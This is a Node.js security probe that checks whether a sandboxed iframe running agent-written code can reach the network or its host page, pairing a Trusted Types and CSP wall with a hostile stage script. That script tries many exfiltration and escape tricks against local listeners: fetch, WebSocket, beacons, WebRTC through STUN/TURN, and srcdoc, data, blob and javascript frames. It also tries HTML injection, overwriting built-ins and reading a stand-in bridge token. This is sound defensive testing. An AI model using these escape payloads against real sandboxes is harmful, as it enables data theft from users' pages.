#!/usr/bin/env node
// The isolation probe of the companion canvas (_docs/inbox/agent-figures-proposal.md, phase C1).
//
// A canvas stage is a sandboxed frame that runs code an agent wrote. It must not reach the bridge,
// the page around it, or any network. This probe serves a hostile stage and counts every contact
// with three local listeners: HTTP and WebSocket, UDP (STUN), and TCP (TURN).
//
//   node _tools/canvas-walls.mjs             serve, and print an address to open in the browser to test
//   node _tools/canvas-walls.mjs --chromium  drive the installed Playwright Chromium, exit 1 on a leak
//
// It runs the stage twice. The control run has the frame and the policy but not the prelude. It must
// leak through WebRTC. If it does not, the engine has no WebRTC and the second run proves less.

import http from 'node:http'
import dgram from 'node:dgram'
import net from 'node:net'
import { createRequire } from 'node:module'

const SECRET = 'bridge-token-0123456789'
const RUN_MS = 5000

const hits = { control: [], walls: [] }
const seen = { control: [], walls: [] }
let current = 'control'
const hit = what => hits[current].push(what)

const outside = http.createServer((req, res) => {
  hit(`HTTP ${req.method} ${req.url}`)
  res.setHeader('access-control-allow-origin', '*')
  res.end('x')
})
outside.on('upgrade', (req, socket) => { hit(`WebSocket ${req.url}`); socket.destroy() })
const stun = dgram.createSocket('udp4')
stun.on('message', m => hit(`UDP ${m.length} bytes`))
const turn = net.createServer(s => { hit('TCP TURN'); s.on('error', () => {}); s.destroy() })

const listen = s => new Promise(ok => s.listen(0, '127.0.0.1', () => ok(s.address().port)))
const OUT = `http://127.0.0.1:${await listen(outside)}`
await new Promise(ok => stun.bind(0, '127.0.0.1', ok))
const ICE = JSON.stringify([
  { urls: `stun:127.0.0.1:${stun.address().port}` },
  { urls: `turn:127.0.0.1:${await listen(turn)}?transport=tcp`, username: 'a', credential: 'b' },
])

// The wall. It runs before any other script of the stage. It refuses to go on without Trusted Types.
// It keeps its own references to the built-ins that it uses, because the stage can replace them.
function prelude() {
  const E = TypeError, S = String, apply = Reflect.apply
  const index = String.prototype.indexOf, lower = String.prototype.toLowerCase
  const has = (text, words) => {
    text = apply(lower, text, [])
    for (let i = 0; i < words.length; i++) if (apply(index, text, [words[i]]) !== -1) return true
    return false
  }
  const tags = ['frame', 'object', 'embed', 'srcdoc', 'xsl'], sinks = ['srcdoc', 'document']
  if (!window.trustedTypes) {
    parent.postMessage(['wall', 'no Trusted Types: the stage must not start'], '*')
    window.stop()
    throw new E('no Trusted Types')
  }
  trustedTypes.createPolicy('default', {
    createHTML(html, type, sink) {
      html = S(html)
      if (has(S(sink), sinks) || has(html, tags)) throw new E('blocked: ' + sink)
      return html
    },
    createScript: x => x,
    createScriptURL() { throw new E('blocked: script address') },
  })
  for (const k of ['RTCPeerConnection', 'webkitRTCPeerConnection', 'RTCDataChannel'])
    Object.defineProperty(window, k, { value: undefined, configurable: false, writable: false })
}

function hostile(OUT, ICE, SECRET) {
  const say = (name, v) => top.postMessage([name, String(v).slice(0, 160)], '*')
  const attempt = (name, f) => {
    try {
      const v = f()
      if (v && v.then) v.then(x => say(name, 'returned ' + x), e => say(name, 'refused ' + e.message))
      else say(name, 'returned ' + v)
    } catch (e) { say(name, 'threw ' + e.message) }
  }
  const dial = 'const p=new RTCPeerConnection({iceServers:' + ICE + '});p.createDataChannel("x");' +
    'p.createOffer().then(o=>p.setLocalDescription(o));'
  const payload = name => '<script>top.postMessage(["ESCAPED","' + name + '"],"*");' + dial + '</' + 'script>'
  const frame = (name, f) => attempt(name, () => {
    const i = document.createElement('iframe')
    f(i, payload(name))
    if (!i.isConnected) document.body.append(i)
  })
  const add = (tag, props) => document.body.append(Object.assign(document.createElement(tag), props))

  attempt('ran', () => 'yes')
  attempt('fetch', () => fetch(OUT + '/fetch'))
  attempt('fetch-bridge', () => fetch('/chrome/' + SECRET).then(r => r.status))
  attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', OUT + '/xhr'); x.send() })
  attempt('websocket', () => { new WebSocket(OUT.replace('http', 'ws') + '/ws') })
  attempt('beacon', () => navigator.sendBeacon(OUT + '/beacon', 'd'))
  attempt('eventsource', () => { new EventSource(OUT + '/es') })
  attempt('webtransport', () => { new WebTransport(OUT.replace('http', 'https') + '/wt') })
  attempt('import', () => import(OUT + '/mod.js'))
  attempt('worker', () => { new Worker(URL.createObjectURL(new Blob(['fetch("' + OUT + '/worker")']))) })
  attempt('image', () => { new Image().src = OUT + '/image' })
  attempt('font', () => new FontFace('x', 'url(' + OUT + '/font)').load())
  attempt('script', () => add('script', { src: OUT + '/script' }))
  attempt('stylesheet', () => add('link', { rel: 'stylesheet', href: OUT + '/css' }))
  attempt('prefetch', () => add('link', { rel: 'prefetch', href: OUT + '/prefetch' }))
  attempt('preconnect', () => add('link', { rel: 'preconnect', href: OUT }))
  attempt('parent', () => parent.document.body.innerHTML)
  attempt('referrer', () => document.referrer || 'empty')
  attempt('storage', () => localStorage.length)
  attempt('top-navigation', () => { top.location = OUT + '/top' })
  attempt('window-open', () => window.open(OUT + '/open'))
  attempt('form', () => { const f = document.createElement('form'); f.action = OUT + '/form'; document.body.append(f); f.submit() })
  attempt('ping', () => { const a = document.createElement('a'); a.href = '#'; a.ping = OUT + '/ping'; document.body.append(a); a.click() })
  attempt('speculation', () => add('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [OUT + '/speculation'] }] }) }))

  attempt('webrtc', () => (0, eval)(dial))
  attempt('webrtc-restore', () => { delete window.RTCPeerConnection; return typeof RTCPeerConnection })
  frame('srcdoc', (i, h) => { i.srcdoc = h })
  frame('srcdoc-attribute', (i, h) => i.setAttribute('SrcDoc', h))
  frame('srcdoc-attribute-ns', (i, h) => i.setAttributeNS(null, 'srcdoc', h))
  frame('srcdoc-node', (i, h) => { const a = document.createAttribute('srcdoc'); a.value = h; i.setAttributeNode(a) })
  frame('srcdoc-node-late', (i, h) => { const a = document.createAttribute('srcdoc'); i.setAttributeNode(a); a.value = h })
  frame('srcdoc-node-text', (i, h) => { const a = document.createAttribute('srcdoc'); i.setAttributeNode(a); a.textContent = h })
  frame('srcdoc-moved', (i, h) => {
    const d = document.createElement('div'); d.setAttribute('srcdoc', h)
    const a = d.getAttributeNode('srcdoc'); d.removeAttributeNode(a); i.setAttributeNode(a)
  })
  frame('blank', i => { document.body.append(i); return i.contentWindow.RTCPeerConnection })
  frame('javascript', i => { i.src = 'javascript:top.postMessage(["ESCAPED","javascript"],"*")' })
  frame('data', (i, h) => { i.src = 'data:text/html,' + encodeURIComponent(h) })
  frame('blob', (i, h) => { i.src = URL.createObjectURL(new Blob([h], { type: 'text/html' })) })
  const quoted = name => '<iframe srcdoc="' + payload(name).replace(/"/g, '&quot;') + '"></iframe>'
  attempt('inner-html', () => { const d = document.createElement('div'); document.body.append(d); d.innerHTML = quoted('inner-html') })
  attempt('outer-html', () => { const d = document.createElement('div'); document.body.append(d); d.outerHTML = quoted('outer-html') })
  attempt('adjacent-html', () => document.body.insertAdjacentHTML('beforeend', quoted('adjacent-html')))
  attempt('unsafe-html', () => { const d = document.createElement('div'); document.body.append(d); d.setHTMLUnsafe(quoted('unsafe-html')) })
  attempt('fragment', () => document.body.append(document.createRange().createContextualFragment(quoted('fragment'))))
  attempt('parser', () => document.body.append(document.adoptNode(new DOMParser().parseFromString(quoted('parser'), 'text/html').body.firstChild)))
  attempt('second-policy', () => { trustedTypes.createPolicy('default', { createHTML: x => x }) })

  // Last, replace the built-ins that a careless wall uses, then try again.
  setTimeout(() => {
    RegExp.prototype.test = () => false
    RegExp.prototype.exec = () => null
    frame('replaced-regexp', (i, h) => { i.srcdoc = h })
    String.prototype.indexOf = () => -1
    String.prototype.includes = () => false
    String.prototype.toLowerCase = () => ''
    Reflect.apply = () => -1
    Function.prototype.call = () => -1
    Array.prototype[Symbol.iterator] = function* () {}
    const i = document.createElement('iframe')
    try { i.srcdoc = payload('replaced-builtins') } catch (e) {}
    document.body.append(i)
  }, 800)
  setTimeout(() => { const a = document.createElement('a'); a.href = OUT + '/link'; document.body.append(a); a.click() }, 1600)
  setTimeout(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + OUT + '/meta'; document.head.append(m) }, 2000)
  setTimeout(() => { location = OUT + '/self' }, 2400)
}

const stagePolicy = walls => [
  "default-src 'none'", "script-src 'unsafe-inline' 'unsafe-eval'", "style-src 'unsafe-inline'",
  'img-src data: blob:', 'font-src data:', "connect-src 'none'", "form-action 'none'",
  "frame-src 'none'", "worker-src 'none'", "object-src 'none'", "base-uri 'none'", 'sandbox allow-scripts',
  "webrtc 'block'",
  ...(walls ? ["require-trusted-types-for 'script'", 'trusted-types default'] : []),
].join('; ')

const chrome = `<!doctype html><meta charset=utf-8><title>canvas walls</title>
<body style="font:14px system-ui"><pre id=out>The probe runs for about ${(RUN_MS * 2) / 1000} seconds.</pre><script>
const wait = ms => new Promise(ok => setTimeout(ok, ms))
;(async () => {
  for (const run of ['control', 'walls']) {
    await fetch('/begin/' + run)
    const log = []
    const on = e => { if (Array.isArray(e.data)) log.push(e.data) }
    addEventListener('message', on)
    const f = document.createElement('iframe')
    f.sandbox = 'allow-scripts'; f.referrerPolicy = 'no-referrer'; f.src = '/stage/' + run
    document.body.append(f)
    await wait(${RUN_MS})
    removeEventListener('message', on); f.remove()
    await fetch('/end/' + run, { method: 'POST', body: JSON.stringify(log) })
  }
  out.textContent = await (await fetch('/report')).text()
  document.title = 'done'
})()
</script>`

function report() {
  const lines = [], names = r => seen[r].filter(x => x[0] === 'ESCAPED').map(x => x[1])
  const ran = r => seen[r].some(x => x[0] === 'ran')
  const refused = seen.walls.find(x => x[0] === 'wall')
  const control = hits.control.some(h => /^(UDP|TCP)/.test(h))
  let verdict
  if (refused) verdict = 'REFUSED  ' + refused[1]
  else if (!ran('control') || !ran('walls')) verdict = 'NO RESULT  The stage did not run.'
  else if (hits.walls.length || names('walls').length) verdict = 'LEAK'
  else if (!control) verdict = 'NOT PROVEN  The control run did not leak, so this engine does not test the WebRTC wall.'
  else verdict = 'HELD'
  lines.push(verdict, '')
  for (const r of ['control', 'walls']) {
    lines.push(`${r}: outside contact: ${[...new Set(hits[r])].join(', ') || 'none'}`)
    lines.push(`${r}: frames that ran their own code: ${names(r).join(', ') || 'none'}`)
  }
  lines.push('', 'What each attempt gave behind the walls:')
  for (const [k, v] of seen.walls) lines.push(`  ${k.padEnd(20)} ${v}`)
  return lines.join('\n')
}

const server = http.createServer((req, res) => {
  const [, what, run] = req.url.split('/')
  const html = (body, policy) => {
    res.setHeader('content-type', 'text/html')
    if (policy) res.setHeader('content-security-policy', policy)
    res.end(body)
  }
  if (what === '') return html(chrome, "default-src 'self'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src 'self'; frame-src 'self'")
  if (what === 'stage' && run in hits) {
    const attack = `<script>(${hostile})(${JSON.stringify(OUT)}, ${JSON.stringify(ICE)}, ${JSON.stringify(SECRET)})</script>`
    const css = `<style>@import url(${OUT}/css-import);body{background:url(${OUT}/css-image)}</style>`
    const wall = run === 'walls' ? `<script>(${prelude})()</script>` : ''
    return html(`<!doctype html><head>${wall}${css}</head><body>${attack}</body>`, stagePolicy(run === 'walls'))
  }
  if (what === 'begin' && run in hits) { current = run; return res.end() }
  if (what === 'end' && run in hits) {
    let body = ''
    req.on('data', d => { body += d })
    req.on('end', () => { seen[run] = JSON.parse(body); res.end() })
    return
  }
  if (what === 'report') return res.end(report())
  res.statusCode = 404
  res.end()
})
const address = `http://127.0.0.1:${await listen(server)}/`

if (process.argv.includes('--chromium')) {
  const { chromium } = createRequire(import.meta.url)('playwright')
  const browser = await chromium.launch()
  const page = await browser.newPage()
  await page.goto(address)
  await page.waitForFunction(() => document.title === 'done', null, { timeout: RUN_MS * 4 })
  await browser.close()
  const text = report()
  console.log(`Chromium ${browser.version()}\n${text}`)
  process.exit(text.startsWith('HELD') ? 0 : 1)
}
console.log(`Open ${address} in the browser to test. Stop with Ctrl+C.`)
